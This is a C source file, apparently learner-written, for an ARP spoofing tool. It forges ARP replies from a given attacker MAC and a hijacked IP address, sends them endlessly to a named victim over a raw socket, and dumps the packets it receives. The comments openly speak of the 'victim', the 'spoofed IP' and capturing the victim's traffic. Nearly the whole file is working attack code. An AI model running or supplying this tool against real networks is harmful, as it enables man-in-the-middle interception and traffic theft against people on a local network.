#define _GNU_SOURCE
#include <stdio.h>
#include <sys/ioctl.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <linux/if_packet.h>
#include <linux/if_ether.h>
#include <linux/if_arp.h>
#include <unistd.h>

/* Sends an ARP request and listens for reply. */
struct arp_payload
{
	unsigned char sha[6];
	unsigned char spa[4];
	unsigned char tha[6];
	unsigned char tpa[4];
};

int main(int argc, char *argv[]) {
	ssize_t size;
	const char *DEVICE, *MY_IP, *IP;
	char buf[BUFSIZ];
	int sockfd, ret, ifindex;
	struct ifreq ifr;
	struct sockaddr_ll arp_addr;
	unsigned char msg[sizeof(struct ethhdr) + sizeof(struct arphdr) + sizeof(struct arp_payload)]; //msg is a array of bytes length of eth header, arp header, and arp payload
	struct ethhdr *eh = (struct ethhdr *) msg; //put this at msg's address
	struct arphdr *arp = (struct arphdr *) (msg + sizeof(struct ethhdr)); //put arp header next to eth header
	struct arp_payload *arp_payload = (struct arp_payload *) (msg + sizeof(struct ethhdr) + sizeof(struct arphdr));//put arp payload at the end of it all
	//args1 is name of my interface
	//arg 2 is my mac address
	//arg 3 is hijacked ip
	//arg 4 the vicitim mac address
	//arg 5 is victim ip
	if (argc != 6) {
		fprintf(stderr, "usage: %s MY-INTERFACE MY-MAC HIJACKED-IP MAC IP\n", argv[0]);
		exit(EXIT_FAILURE);
	}
	//arg 2 is my mac address
	DEVICE = argv[1];
	//eth header gets its bytes set to mac address given, my mac address
	ret = sscanf(
		argv[2],
		"%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
		&eh->h_source[0],
		&eh->h_source[1],
		&eh->h_source[2],
		&eh->h_source[3],
		&eh->h_source[4],
		&eh->h_source[5]
	);//error handling
	if (ret != 6) {
		fprintf(stderr, "bad MY-MAC\n");
		exit(EXIT_FAILURE);
	}

	MY_IP = argv[3]; //char of my fake IP
	IP = argv[5]; //char of target ip
	ret = sscanf(
		argv[4],
		"%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
		&eh->h_dest[0],
		&eh->h_dest[1],
		&eh->h_dest[2],
		&eh->h_dest[3],
		&eh->h_dest[4],
		&eh->h_dest[5]
	);
	if (ret != 6) {
		fprintf(stderr, "bad destination mac\n");
		exit(EXIT_FAILURE);
	}

	sockfd = socket(PF_PACKET, SOCK_RAW, htons(ETH_P_ALL)); //create my raw socket
	if (-1 == sockfd) {
		perror("could not open raw socket for ARP");
		exit(EXIT_FAILURE);
	}

	strncpy(ifr.ifr_name, DEVICE, IFNAMSIZ); //set ifr_name to string of device
	ret = ioctl(sockfd, SIOCGIFINDEX, &ifr); //retrieves 
	if (-1 == ret) {
		perror("getting device index failed");
		exit(EXIT_FAILURE);
	}

	ifindex = ifr.ifr_ifindex; //now have the index of my device
	//arp header
	arp_addr.sll_family = PF_PACKET;
	arp_addr.sll_protocol = htons(ETH_P_ARP); //htons converts this to ?
	arp_addr.sll_ifindex = ifindex;
	arp_addr.sll_hatype = ARPHRD_ETHER; //ethernet is my protocl type from txt
	arp_addr.sll_pkttype = PACKET_OTHERHOST; //help here
	arp_addr.sll_halen = 0; //I think this should be 6? see below I think it may default to 8
	arp_addr.sll_addr[0] = eh->h_dest[0]; //arp adress is grabbed from the ethernet header I setup earlier
	arp_addr.sll_addr[1] = eh->h_dest[1];
	arp_addr.sll_addr[2] = eh->h_dest[2];
	arp_addr.sll_addr[3] = eh->h_dest[3];
	arp_addr.sll_addr[4] = eh->h_dest[4];
	arp_addr.sll_addr[5] = eh->h_dest[5];
	arp_addr.sll_addr[6] = 0x00; //last 2 bytes arent used because mac address is 6 byes
	arp_addr.sll_addr[7] = 0x00;

	eh->h_proto = htons(ETH_P_ARP); //ethernet protocol gets set to arp

	arp->ar_hrd  = htons(ETH_P_802_3); //ethernet protocol is 1
	arp->ar_pro  = htons(ETH_P_IP); //idk
	arp->ar_hln  = 0x06; //length of mac adress is 6
	arp->ar_pln  = 0x04; //length of ipv4 is 4
	arp->ar_op   = htons(ARPOP_REPLY); //this is operation type change to 2 for reply
// 	struct arp_payload
// {
// unsigned char sender_hardware_address [6]; this will be replaced with my own hardware address
// unsigned char sender_protocol_address [4]; this is replaced with the spoofed IP address
// unsigned char target_hardware_address [6];
// unsigned char target_protocol_address [4];
// };
	arp_payload->sha[0] = eh->h_source[0];
	arp_payload->sha[1] = eh->h_source[1]; //our own mac address
	arp_payload->sha[2] = eh->h_source[2]; //sender hardware address is grabbed from earlier (mac)
	arp_payload->sha[3] = eh->h_source[3];
	arp_payload->sha[4] = eh->h_source[4];
	arp_payload->sha[5] = eh->h_source[5];

	inet_pton(PF_INET, MY_IP, arp_payload->spa); //converts my string IP to my correct binary format
	arp_payload->tha[0] = eh->h_dest[0];
	arp_payload->tha[1] = eh->h_dest[1];
	arp_payload->tha[2] = eh->h_dest[2];
	arp_payload->tha[3] = eh->h_dest[3];
	arp_payload->tha[4] = eh->h_dest[4];
	arp_payload->tha[5] = eh->h_dest[5]; //target hardware address is set to the destination from earlier

	inet_pton(PF_INET, IP, arp_payload->tpa); //turns string ip into the binary number

	//send tons of ARP packets to make sure vicitim recieves them along with reciving any packets that the victim plans to send
	for (;;) {
		size = sendto(sockfd, msg, sizeof msg, 0, (struct sockaddr *) &arp_addr, sizeof arp_addr);
		if (-1 == size) {
			perror("error sending");
			exit(EXIT_FAILURE);
		}
		struct sockaddr recv_addr;
		socklen_t recv_addr_size = sizeof recv_addr;

		size = recvfrom(sockfd, buf, sizeof buf, 0, &recv_addr, &recv_addr_size);
		if (-1 == size) {
			perror("failed to receive from raw socket");
			exit(EXIT_FAILURE);
		}
		write(STDOUT_FILENO, buf, size);
		
	}
}
